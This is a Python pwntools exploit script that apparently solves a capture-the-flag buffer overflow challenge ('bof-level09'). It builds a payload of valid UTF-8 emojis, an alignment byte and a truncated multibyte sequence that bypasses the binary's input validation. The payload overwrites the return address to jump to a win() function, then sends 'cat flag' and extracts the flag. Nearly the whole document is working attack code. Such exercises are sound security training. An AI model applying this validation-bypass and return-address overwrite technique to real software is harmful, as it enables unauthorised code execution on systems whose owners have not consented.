#!/usr/bin/env python
import re
from pwn import *

e = ELF('./bof-level09')
p = e.process()

# exploit the program!

# Each emoji is 4 bytes in UTF-8, so generating a sequence
# of valid emojis can fill the buffer up to the exact overwrite point.
# Join the emojis together and add one extra byte for alignment,
# then add an incomplete one to bypass validation logic.
# in order to reach and overwrite the return address.
# so that execution jumps to win()
# instead of the original return address.

emojis = [p32(0x1f600 + i).decode('utf-32-le').encode('utf-8') for i in range(37)]
payload = b"".join(emojis)
payload += b"A"
payload += b"\xf0\x9f\x9a"

win_addr = p64(e.symbols['win'])
payload += win_addr

p.sendline(payload)

# get the flag
# p.interactive()
sleep(0.5)
p.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', p.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
